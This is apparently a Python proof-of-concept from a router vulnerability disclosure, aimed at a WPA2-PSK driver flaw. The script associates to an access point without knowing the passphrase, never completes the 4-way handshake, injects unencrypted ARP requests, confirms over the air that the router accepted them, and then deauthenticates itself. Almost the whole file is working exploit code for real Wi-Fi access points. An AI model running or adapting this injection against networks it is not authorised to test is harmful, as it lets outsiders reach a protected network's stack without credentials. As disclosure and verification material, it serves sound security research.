#!/usr/bin/env python3
"""Unencrypted data frames are accepted from an associated station before the 4-way handshake has completed.

On a WPA2-PSK network a station can associate without knowing the passphrase (the passphrase is only proven in the
4-way handshake). This proof associates, never answers the handshake, and sends three UNENCRYPTED ARP requests.
On an affected driver they are accepted and delivered to the router's own network stack: the access point's ARP table
learns SENDER_IP at --sta. The result is verified automatically over the air (the router's ARP reply is captured,
with retries for up to ~12 s); if no reply is heard, the fallback is plain English — the shell check appears only
with --technical.
With --control the association is done but no data frame is sent.
The station record lives only until the handshake times out (a few seconds), then the sequence can be repeated.
"""
import time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def main():
    p = A.base_parser(__doc__)
    p.add_argument('sender_ip'); p.add_argument('target_ip'); p.add_argument('--control', action='store_true')
    a = p.parse_args()
    air = A.Air(a); ssid = a.ssid.encode(); sta = d.mac(a.sta); air.listen()
    sip, tip = [bytes(int(x) for x in s.split('.')) for s in (a.sender_ip, a.target_ip)]
    A.say('authentication status', A.open_auth(air, sta))
    r = A.associate(air, sta, ssid, d.rsn(d.AKM_PSK, 0) + d.TAIL)
    A.say('WPA2-PSK association:', 'no response seen' if r is None else 'status %d AID %d' % r)
    if not a.control:
        A.say('3 unencrypted ARP requests (who-has %s tell %s). The script listens for the router\'s\n'
              '        answer itself and re-sends them for up to ~12 s — nothing to check by hand'
              % (a.target_ip, a.sender_ip))
        arp = A.arp_rounds(air, sta, sip, tip)
        if a.dry_run:
            A.say('(dry-run: listening for the router\'s ARP reply is skipped)')
        elif arp is not None:
            A.say('RESULT: VERIFIED over the air — the router answered the unencrypted ARP request from a\n'
                  '        station that never finished the login: "%s is at %s". The plaintext frame reached\n'
                  '        the router\'s network stack. Nothing needs to be checked on the router itself.'
                  % ('.'.join(str(x) for x in arp['spa']), d.macs(arp['sha'])))
        else:
            A.say('RESULT: not confirmed over the air: no ARP reply was heard within ~12 s. Some routers\n'
                  '        silently accept the frames without answering, so this alone does not clear the router.\n'
                  '        ' + A.arp_fallback_hint(d.macs(sta), a.technical))
    time.sleep(0.4)
    time.sleep(2); air.send(d.deauth(air.bssid, sta), 'deauthentication (clean-up)'); air.close()


if __name__ == '__main__':
    main()
